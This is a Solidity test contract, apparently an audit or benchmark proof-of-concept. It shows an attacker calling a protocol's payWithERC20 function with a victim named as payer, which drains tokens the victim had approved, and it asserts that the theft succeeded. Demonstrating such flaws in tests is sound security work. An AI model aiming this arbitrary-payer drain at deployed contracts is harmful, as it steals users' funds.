// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        uint256 amount = 100e18;
        mockToken.mint(victim, amount);

        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        uint256 victimBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not receive drained tokens");
        assertEq(mockToken.balanceOf(victim), victimBefore - amount, "victim balance was not drained");
    }
}
